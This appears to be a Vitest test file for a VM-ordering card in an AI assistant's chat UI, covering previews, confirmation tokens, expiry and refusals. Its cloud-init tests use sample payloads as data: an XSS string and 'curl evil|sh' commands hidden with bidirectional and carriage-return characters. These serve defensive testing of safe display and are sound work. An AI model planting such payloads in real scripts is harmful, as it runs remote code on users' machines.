import { act, render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { beforeEach, describe, expect, it, vi } from 'vitest';

import { updateBlocks } from '@/ai-assistant/lib/blocks/blockManager';
import {
  clearConfirmationSent,
  clearConfirmationTokens,
} from '@/ai-assistant/lib/blocks/confirmationTokens';
import { UIBlock } from '@/ai-assistant/lib/types';
import { useNotify } from '@/store/notify';

import {
  VMOrderActions,
  VMOrderBlock,
  VMOrderFormProvider,
} from './VMOrderBlock';

const previewReply = (id: string) => ({
  id,
  role: 'assistant',
  metadata: {
    custom: { blocks: [{ key: 'vm_order', order_status: 'preview' }] },
  },
});

const h = vi.hoisted(() => ({
  isLast: true,
  isRunning: false,
  append: vi.fn(),
  messageId: 'reply-1',
  messages: [] as unknown[],
}));

vi.mock('@assistant-ui/react', () => ({
  ThreadPrimitive: {
    Suggestion: ({ children }: any) => <>{children}</>,
  },
  useAuiState: (selector) =>
    selector({
      message: { isLast: h.isLast, id: h.messageId },
      thread: { isRunning: h.isRunning, messages: h.messages },
    }),
  useAui: () => ({ thread: () => ({ append: h.append }) }),
}));

vi.mock('@/core/Link', () => ({
  Link: ({ children, params, state }: any) => (
    <a href="#test" data-state={state} data-params={JSON.stringify(params)}>
      {children}
    </a>
  ),
}));

vi.mock('@/core/CopyToClipboardButton', () => ({
  CopyToClipboardButton: ({ value }: { value: string }) => (
    <button type="button" aria-label="Copy" data-copy-value={value}>
      Copy
    </button>
  ),
}));

const mockBlock = (fields: Partial<UIBlock>): UIBlock => ({
  id: 'b1',
  key: 'vm_order',
  content: '',
  status: 'complete',
  ...fields,
});

describe('VMOrderBlock', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    h.isLast = true;
    h.isRunning = false;
    h.messageId = 'reply-1';
    h.messages = [previewReply('reply-1')];
    clearConfirmationTokens();
  });

  it('renders a skeleton loader when block is loading', () => {
    render(
      <VMOrderFormProvider>
        <VMOrderBlock block={mockBlock({ status: 'loading' })} />
      </VMOrderFormProvider>,
    );

    expect(screen.queryByText('VM')).not.toBeInTheDocument();
    expect(screen.queryByRole('heading')).not.toBeInTheDocument();
  });

  it('renders preview mode with VM details and confirmation prompt', () => {
    render(
      <VMOrderFormProvider>
        <VMOrderBlock
          block={mockBlock({
            name: 'my-test-vm',
            project: 'Test Project',
            organization: 'Test Org',
            flavor: 'm1.medium',
            image: 'Ubuntu 22.04',
            network: 'public-net',
            ssh_key_name: 'my-ssh-key',
            system_volume_size: 40,
            confirmation_token: 'token-1',
          })}
        />
        <VMOrderActions
          block={mockBlock({
            name: 'my-test-vm',
            project: 'Test Project',
            organization: 'Test Org',
            confirmation_token: 'token-1',
          })}
        />
      </VMOrderFormProvider>,
    );

    expect(
      screen.getByText('Here is the preview of changes:'),
    ).toBeInTheDocument();
    expect(screen.getByText('my-test-vm')).toBeInTheDocument();
    expect(screen.getByText('MT')).toBeInTheDocument(); // Initials
    expect(screen.getByText('Project: Test Project')).toBeInTheDocument();
    expect(screen.getByText('Organization: Test Org')).toBeInTheDocument();
    expect(screen.getByText('Size')).toBeInTheDocument();
    expect(screen.getByText('m1.medium')).toBeInTheDocument();
    expect(screen.getByText('OS')).toBeInTheDocument();
    expect(screen.getByText('Ubuntu 22.04')).toBeInTheDocument();
    expect(screen.getByText('Network')).toBeInTheDocument();
    expect(screen.getByText('public-net')).toBeInTheDocument();
    expect(screen.getByText('SSH Key')).toBeInTheDocument();
    expect(screen.getByText('my-ssh-key')).toBeInTheDocument();
    expect(screen.getByText('Volume')).toBeInTheDocument();
    expect(screen.getByText('40 GB')).toBeInTheDocument();
    expect(
      screen.getByText('Do you confirm these changes?'),
    ).toBeInTheDocument();

    // Action buttons
    expect(screen.getByRole('button', { name: /Modify/i })).toBeInTheDocument();
    expect(screen.getByRole('button', { name: /Create/i })).toBeInTheDocument();
  });

  it('renders form mode for flavor and image selection', () => {
    render(
      <VMOrderFormProvider>
        <VMOrderBlock
          block={mockBlock({
            order_status: 'form',
            name: 'staging-vm',
            project: 'Test Project',
            organization: 'Test Org',
            flavors: [
              { name: 'small', cores: 1, ram: 2048 },
              { name: 'medium', cores: 2, ram: 4096 },
            ],
            images: [
              { name: 'Debian 12', min_disk: 10, min_ram: 1024 },
              { name: 'Ubuntu 24.04', min_disk: 20, min_ram: 2048 },
            ],
          })}
        />
        <VMOrderActions
          block={mockBlock({
            order_status: 'form',
          })}
        />
      </VMOrderFormProvider>,
    );

    expect(
      screen.getByText('Please select a flavor and image for your VM.'),
    ).toBeInTheDocument();
    expect(screen.getByText('Configure your VM:')).toBeInTheDocument();
    expect(screen.getByText('VM Size')).toBeInTheDocument();
    expect(screen.getByText('Operating System')).toBeInTheDocument();

    // Modify is available; Continue is disabled until selections are made
    expect(screen.getByRole('button', { name: /Modify/i })).toBeInTheDocument();
    const continueBtn = screen.getByRole('button', { name: /Continue/i });
    expect(continueBtn).toBeDisabled();
  });

  it('renders warning alert in form mode when flavors or images are missing', () => {
    render(
      <VMOrderFormProvider>
        <VMOrderBlock
          block={mockBlock({
            order_status: 'form',
            name: 'staging-vm',
            flavors: [],
            images: [],
          })}
        />
      </VMOrderFormProvider>,
    );

    expect(
      screen.getByText('No flavors or images available.'),
    ).toBeInTheDocument();
  });

  it('renders project selection form in project_form mode', () => {
    render(
      <VMOrderFormProvider>
        <VMOrderBlock
          block={mockBlock({
            order_status: 'project_form',
            projects: [
              { uuid: 'p-1', name: 'Alpha', organization: 'Org A' },
              { uuid: 'p-2', name: 'Beta', organization: 'Org B' },
            ],
          })}
        />
        <VMOrderActions
          block={mockBlock({
            order_status: 'project_form',
          })}
        />
      </VMOrderFormProvider>,
    );

    expect(
      screen.getByText('Please select a project to create your VM in.'),
    ).toBeInTheDocument();
    expect(screen.getByText('Project')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: /Continue/i })).toBeDisabled();
  });

  it('renders cloud provider selection form in offering_form mode', () => {
    render(
      <VMOrderFormProvider>
        <VMOrderBlock
          block={mockBlock({
            order_status: 'offering_form',
            offerings: [
              { uuid: 'off-1', name: 'OpenStack Riga' },
              { uuid: 'off-2', name: 'OpenStack Tallinn' },
            ],
          })}
        />
        <VMOrderActions
          block={mockBlock({
            order_status: 'offering_form',
          })}
        />
      </VMOrderFormProvider>,
    );

    expect(
      screen.getByText('Please select a cloud provider for your VM.'),
    ).toBeInTheDocument();
    expect(screen.getByText('Cloud provider')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: /Continue/i })).toBeDisabled();
  });

  it('renders success state with order ID and notifies user', () => {
    render(
      <VMOrderFormProvider>
        <VMOrderBlock
          block={mockBlock({
            status: 'streaming',
            order_status: 'success',
            order_id: 'order-uuid-1234',
            name: 'prod-vm',
            project: 'Prod Project',
            message: 'Your VM has been provisioned.',
          })}
        />
        <VMOrderActions
          block={mockBlock({
            order_status: 'success',
            order_id: 'order-uuid-1234',
          })}
        />
      </VMOrderFormProvider>,
    );

    expect(
      screen.getByText('VM order created successfully!'),
    ).toBeInTheDocument();
    expect(
      screen.getByText('Your VM has been provisioned.'),
    ).toBeInTheDocument();
    expect(screen.getByText('order-uuid-1234')).toBeInTheDocument();
    expect(useNotify().showSuccess).toHaveBeenCalledWith(
      'Operation completed successfully',
    );

    // Actions footer returns null in success state
    expect(
      screen.queryByRole('button', { name: /Create/i }),
    ).not.toBeInTheDocument();
    expect(
      screen.queryByRole('button', { name: /Modify/i }),
    ).not.toBeInTheDocument();
  });

  it('renders error state when VM creation failed', () => {
    render(
      <VMOrderFormProvider>
        <VMOrderBlock
          block={mockBlock({
            order_status: 'error',
            error: 'Quota limit exceeded: insufficient RAM',
          })}
        />
        <VMOrderActions
          block={mockBlock({
            order_status: 'error',
            error: 'Quota limit exceeded: insufficient RAM',
          })}
        />
      </VMOrderFormProvider>,
    );

    expect(screen.getByText('VM Creation Failed')).toBeInTheDocument();
    expect(
      screen.getByText('Quota limit exceeded: insufficient RAM'),
    ).toBeInTheDocument();

    // Actions footer returns null in error state
    expect(
      screen.queryByRole('button', { name: /Create/i }),
    ).not.toBeInTheDocument();
    expect(
      screen.queryByRole('button', { name: /Modify/i }),
    ).not.toBeInTheDocument();
  });

  describe('success toast', () => {
    const card = (status: UIBlock['status']) =>
      mockBlock({
        status,
        order_status: 'success',
        order_id: 'order',
        name: 'vm-1',
      });

    it('announces a VM created in the running reply', () => {
      render(<VMOrderBlock block={card('streaming')} />);

      expect(useNotify().showSuccess).toHaveBeenCalledOnce();
    });

    it('does not announce it again when the reply ends', () => {
      const { rerender } = render(<VMOrderBlock block={card('streaming')} />);
      rerender(<VMOrderBlock block={card('complete')} />);

      expect(useNotify().showSuccess).toHaveBeenCalledOnce();
    });

    it('stays quiet for a saved card', () => {
      render(<VMOrderBlock block={card('complete')} />);

      expect(useNotify().showSuccess).not.toHaveBeenCalled();
    });
  });

  describe('saved form', () => {
    const form: UIBlock = {
      id: 'vm',
      key: 'vm_order',
      content: '',
      status: 'complete',
      order_status: 'form',
      name: 'vm-1',
      flavors: [{ name: 'small', cores: 1, ram: 1024 }],
      images: [{ name: 'ubuntu' }],
    } as UIBlock;

    const renderForm = (isLast: boolean) => {
      h.isLast = isLast;
      render(
        <VMOrderFormProvider>
          <VMOrderBlock block={form} />
        </VMOrderFormProvider>,
      );
    };

    it('takes choices in the last message', () => {
      renderForm(true);

      expect(screen.getByText('Configure your VM:')).toBeInTheDocument();
    });

    it('is a plain card in an earlier message', () => {
      renderForm(false);

      expect(screen.queryByText('Configure your VM:')).toBeNull();
    });

    it('is a plain card in the read-only views', () => {
      render(<VMOrderBlock block={form} />);

      expect(screen.queryByText('Configure your VM:')).toBeNull();
    });
  });
  describe('confirmation', () => {
    const inAnHour = () => new Date(Date.now() + 3600_000).toISOString();

    const preview = (fields: Partial<UIBlock> = {}) =>
      mockBlock({
        status: 'streaming',
        order_status: 'preview',
        name: 'web-1',
        project: 'Alpha',
        offering: 'OpenStack Riga',
        network: 'net / subnet (10.0.0.0/24)',
        system_volume_size: 20,
        security_groups: ['default', 'ssh'],
        ssh_key_name: 'laptop',
        price: '10.00 EUR per day',
        price_components: [
          'Licenses: 2 × 3.00 = 6.00 EUR per day',
          'Traffic: 0.0125 EUR per GB used',
          'Setup: 25.00 EUR once',
        ],
        confirmation_token: 'secret-token',
        confirmation_expires_at: inAnHour(),
        ...fields,
      });

    const renderPreview = (block: UIBlock) =>
      render(
        <VMOrderFormProvider>
          <VMOrderBlock block={block} />
          <VMOrderActions block={block} />
        </VMOrderFormProvider>,
      );

    it('shows everything that gets ordered', () => {
      renderPreview(preview());

      expect(screen.getByText('OpenStack Riga')).toBeInTheDocument();
      expect(
        screen.getByText('net / subnet (10.0.0.0/24)'),
      ).toBeInTheDocument();
      expect(screen.getByText('20 GB')).toBeInTheDocument();
      expect(screen.getByText('default, ssh')).toBeInTheDocument();
      expect(screen.getByText('laptop')).toBeInTheDocument();
      expect(screen.getByText('10.00 EUR per day')).toBeInTheDocument();
      expect(
        screen.getByText('Licenses: 2 × 3.00 = 6.00 EUR per day'),
      ).toBeInTheDocument();
      expect(
        screen.getByText('Traffic: 0.0125 EUR per GB used'),
      ).toBeInTheDocument();
      expect(screen.getByText('Setup: 25.00 EUR once')).toBeInTheDocument();
    });

    it('leaves the price out when the portal hides prices', () => {
      renderPreview(preview({ price: undefined, price_components: [] }));

      expect(screen.queryByText('Price')).toBeNull();
    });

    it('shows a free offering as no charge', () => {
      renderPreview(preview({ price: 'No charge', price_components: [] }));

      expect(screen.getByText('No charge')).toBeInTheDocument();
    });

    it('sends the token with the Create click and disables the button', async () => {
      const user = userEvent.setup();
      renderPreview(preview());

      const create = screen.getByRole('button', { name: /Create/ });
      await user.click(create);
      await user.click(create);

      expect(h.append).toHaveBeenCalledOnce();
      expect(h.append).toHaveBeenCalledWith({
        content: [{ type: 'text', text: 'Create' }],
        runConfig: { custom: { confirmation_token: 'secret-token' } },
      });
      expect(create).toBeDisabled();
    });

    it('keeps Create disabled while a request runs', () => {
      h.isRunning = true;
      renderPreview(preview());

      expect(screen.getByRole('button', { name: /Create/ })).toBeDisabled();
    });

    it('shows a preview from history as expired, without Create', () => {
      // A stored block keeps the expiry, never the token.
      renderPreview(
        preview({ status: 'complete', confirmation_token: undefined }),
      );

      expect(
        screen.getByText(
          'Preview expired, ask the assistant to prepare it again.',
        ),
      ).toBeInTheDocument();
      expect(screen.queryByRole('button', { name: /Create/ })).toBeNull();
      expect(screen.getByRole('button', { name: /Modify/ })).toBeEnabled();
      expect(screen.queryByText('Do you confirm these changes?')).toBeNull();
    });

    it('disables Create once the preview expires', () => {
      vi.useFakeTimers();
      try {
        renderPreview(
          preview({
            confirmation_expires_at: new Date(Date.now() + 1000).toISOString(),
          }),
        );
        expect(screen.getByRole('button', { name: /Create/ })).toBeEnabled();

        act(() => {
          vi.advanceTimersByTime(1500);
        });

        expect(screen.getByRole('button', { name: /Create/ })).toBeDisabled();
        expect(
          screen.getByTestId('vm-order-preview-expired'),
        ).toBeInTheDocument();
      } finally {
        vi.useRealTimers();
      }
    });

    it('gives each preview of one reply its own Create and token', async () => {
      const user = userEvent.setup();
      const first = preview({
        id: 'a',
        name: 'web-1',
        confirmation_token: 'token-a',
      });
      const second = preview({
        id: 'b',
        name: 'web-2',
        confirmation_token: 'token-b',
      });
      const renderReply = () =>
        render(
          <VMOrderFormProvider>
            <VMOrderBlock block={first} />
            <VMOrderBlock block={second} />
            <VMOrderActions block={first} />
          </VMOrderFormProvider>,
        );
      const { unmount } = renderReply();

      await user.click(screen.getByRole('button', { name: 'Create web-2' }));
      expect(h.append).toHaveBeenLastCalledWith(
        expect.objectContaining({
          runConfig: { custom: { confirmation_token: 'token-b' } },
        }),
      );

      // The confirmation adds a newer message without a preview: the reply
      // is no longer last, but its other preview stays confirmable.
      unmount();
      h.isLast = false;
      h.messages = [previewReply('reply-1'), { id: 'reply-2', role: 'user' }];
      renderReply();

      expect(
        screen.getByRole('button', { name: 'Create web-2' }),
      ).toBeDisabled();
      const other = screen.getByRole('button', { name: 'Create web-1' });
      expect(other).toBeEnabled();
      await user.click(other);
      expect(h.append).toHaveBeenLastCalledWith(
        expect.objectContaining({
          runConfig: { custom: { confirmation_token: 'token-a' } },
        }),
      );
      expect(h.append).toHaveBeenCalledTimes(2);
    });

    it('greys out a preview a later reply replaced', () => {
      h.isLast = false;
      h.messages = [previewReply('reply-1'), previewReply('reply-3')];
      renderPreview(preview());

      expect(screen.queryByRole('button', { name: /Create/ })).toBeNull();
      expect(
        screen.getByText(
          'A newer preview replaced this one. Ask the assistant to prepare it again.',
        ),
      ).toBeInTheDocument();
    });

    it('shows why a preview without a token cannot be confirmed', () => {
      const message =
        'This preview can be confirmed only in an AI assistant chat conversation.';
      renderPreview(preview({ confirmation_token: undefined, message }));

      expect(screen.getByText(message)).toBeInTheDocument();
      expect(screen.queryByRole('button', { name: /Create/ })).toBeNull();
    });

    it('offers no Create in a read-only view', () => {
      render(<VMOrderBlock block={preview()} />);

      expect(screen.queryByRole('button', { name: /Create/ })).toBeNull();
      expect(screen.getByText('Preview (read-only).')).toBeInTheDocument();
    });

    it('finds the token of a preview refetched after the stream', () => {
      updateBlocks([], {
        k: 'vm_order',
        status: 'preview',
        name: 'web-1',
        preview_id: 'p1',
        confirmation_token: 'secret-token',
      } as never);
      // The stored copy has the preview's identity but never its token.
      renderPreview(
        preview({ preview_id: 'p1', confirmation_token: undefined }),
      );

      expect(
        screen.getByRole('button', { name: 'Create web-1' }),
      ).toBeEnabled();
    });

    it('offers Create again after a confirmation that placed no order', async () => {
      const user = userEvent.setup();
      const { rerender } = renderPreview(preview());
      const create = screen.getByRole('button', { name: /Create/ });
      await user.click(create);
      expect(create).toBeDisabled();

      // The run ended with a refusal: the handler releases the token.
      clearConfirmationSent('secret-token');
      h.isRunning = true;
      rerender(
        <VMOrderFormProvider>
          <VMOrderBlock block={preview()} />
        </VMOrderFormProvider>,
      );
      h.isRunning = false;
      rerender(
        <VMOrderFormProvider>
          <VMOrderBlock block={preview()} />
        </VMOrderFormProvider>,
      );

      expect(screen.getByRole('button', { name: /Create/ })).toBeEnabled();
    });

    it('shows invisible characters in names as markers', () => {
      renderPreview(
        preview({
          name: 'web\u200B-1',
          security_groups: ['ssh\u202Eevil'],
        }),
      );

      expect(screen.getByText('web⟨U+200B⟩-1')).toBeInTheDocument();
      expect(screen.getByText('ssh⟨U+202E⟩evil')).toBeInTheDocument();
    });

    it('offers no Create on an older version of the answer', () => {
      const block = preview();
      render(
        <VMOrderFormProvider viewingHistory>
          <VMOrderBlock block={block} />
        </VMOrderFormProvider>,
      );

      expect(screen.queryByRole('button', { name: /Create/ })).toBeNull();
      expect(screen.getByText('Preview (read-only).')).toBeInTheDocument();
    });

    it('shows unset fields of a stored preview as not set, never "null"', () => {
      // A stored block carries every preview field, unset ones as null.
      const stored = {
        ...preview({ status: 'complete', confirmation_token: undefined }),
        ssh_key_name: null,
        security_groups: [],
        has_user_data: false,
        user_data: null,
        user_data_excerpt: null,
        price: null,
        price_components: [],
        message: null,
        confirmation_expires_at: null,
      } as unknown as UIBlock;
      renderPreview(stored);

      expect(screen.queryByText(/null/)).toBeNull();
      expect(screen.queryByText('SSH Key')).toBeNull();
      expect(screen.queryByText('Security groups')).toBeNull();
      expect(screen.queryByText('Price')).toBeNull();
      expect(screen.queryByTestId('vm-order-user-data')).toBeNull();
      expect(
        screen.getByText(
          'Preview expired, ask the assistant to prepare it again.',
        ),
      ).toBeInTheDocument();
    });

    describe('cloud-init script', () => {
      const script =
        '<img src=x onerror="alert(1)"><script>alert(2)</script>\n' +
        'echo **not markdown**\n'.repeat(20);
      const withScript = () =>
        preview({
          has_user_data: true,
          user_data: script,
          user_data_excerpt: script.slice(0, 80) + '…',
        });

      it('flags the script and shows its start as plain text', () => {
        renderPreview(withScript());

        expect(screen.getByTestId('vm-order-user-data')).toHaveTextContent(
          'A cloud-init script will run',
        );
        // The markup comes out as the literal text, not as elements.
        expect(
          screen.getByTestId('vm-order-user-data-script').textContent,
        ).toBe(script.slice(0, 80) + '…');
        expect(screen.queryByRole('img')).toBeNull();
      });

      it('expands to the full script, still as plain text', async () => {
        const user = userEvent.setup();
        renderPreview(withScript());

        const toggle = screen.getByRole('button', {
          name: 'Show the full script',
        });
        expect(toggle).toHaveAttribute('aria-expanded', 'false');
        await user.click(toggle);

        expect(
          screen.getByTestId('vm-order-user-data-script').textContent,
        ).toBe(script);
        expect(toggle).toHaveAttribute('aria-expanded', 'true');
        expect(screen.queryByRole('img')).toBeNull();
        // Markdown emphasis is not interpreted either.
        expect(screen.queryByText('not markdown')).toBeNull();
      });

      it('says how much of the script the folded view hides', () => {
        const long = Array.from({ length: 412 }, (_, i) => `echo ${i}`).join(
          '\n',
        );
        const start = long.split('\n').slice(0, 10).join('\n') + '…';
        renderPreview(
          preview({
            has_user_data: true,
            user_data: long,
            user_data_excerpt: start,
          }),
        );

        expect(
          screen.getByText('Showing the first 10 of 412 lines.'),
        ).toBeInTheDocument();
      });

      it('shows direction-changing characters and warns about them', () => {
        const trojan = 'echo safe \u202E;hs|live lruc\u202C\n';
        renderPreview(
          preview({
            has_user_data: true,
            user_data: trojan,
            user_data_excerpt: trojan,
          }),
        );

        expect(
          screen.getByTestId('vm-order-user-data-script').textContent,
        ).toBe('echo safe ⟨U+202E⟩;hs|live lruc⟨U+202C⟩\n');
        expect(
          screen.getByTestId('vm-order-user-data-hidden-chars'),
        ).toBeInTheDocument();
      });

      it('shows a comment hiding a command behind a lone CR as two lines', () => {
        const script =
          '#cloud-config\n# harmless note\rruncmd: [curl evil|sh]\n';
        renderPreview(
          preview({
            has_user_data: true,
            user_data: script,
            user_data_excerpt: script,
          }),
        );

        expect(
          screen.getByTestId('vm-order-user-data-script').textContent,
        ).toBe(
          '#cloud-config\n# harmless note⟨U+000D⟩\nruncmd: [curl evil|sh]\n',
        );
        expect(
          screen.getByTestId('vm-order-user-data-hidden-chars'),
        ).toBeInTheDocument();
      });

      it('raises no hidden-character warning for a plain script', () => {
        renderPreview(withScript());

        expect(
          screen.queryByTestId('vm-order-user-data-hidden-chars'),
        ).toBeNull();
      });

      it('has no expander when the excerpt is the whole script', () => {
        renderPreview(
          preview({
            has_user_data: true,
            user_data: 'echo hi',
            user_data_excerpt: 'echo hi',
          }),
        );

        expect(screen.getByText('echo hi')).toBeInTheDocument();
        expect(
          screen.queryByRole('button', { name: 'Show the full script' }),
        ).toBeNull();
      });

      it('is not shown without a script', () => {
        renderPreview(preview({ has_user_data: false }));

        expect(screen.queryByTestId('vm-order-user-data')).toBeNull();
      });

      it('stays on the success card', () => {
        renderPreview(
          preview({
            order_status: 'success',
            order_id: 'order-1',
            confirmation_token: undefined,
            has_user_data: true,
            user_data: 'echo hi',
            user_data_excerpt: 'echo hi',
          }),
        );

        expect(screen.getByTestId('vm-order-user-data')).toBeInTheDocument();
        expect(screen.getByText('OpenStack Riga')).toBeInTheDocument();
      });
    });

    it.each([
      'This preview has already been confirmed.',
      'This preview has expired. Ask the assistant to prepare it again.',
      'This preview is no longer valid: a newer preview replaced it. Use the latest preview.',
      'This preview belongs to another conversation. Ask again here.',
      'This confirmation is not valid. Ask the assistant to prepare the VM again.',
      'The offering or its prices changed since the preview. Ask the assistant to prepare it again.',
      'You do not have permission to create orders in this project.',
    ])('renders the refusal "%s" without actions', (error) => {
      renderPreview(
        mockBlock({ order_status: 'error', error, status: 'streaming' }),
      );

      expect(screen.getByText('VM Creation Failed')).toBeInTheDocument();
      expect(screen.getByText(error)).toBeInTheDocument();
      expect(screen.queryByRole('button', { name: /Create/ })).toBeNull();
      expect(useNotify().showSuccess).not.toHaveBeenCalled();
    });
  });
});
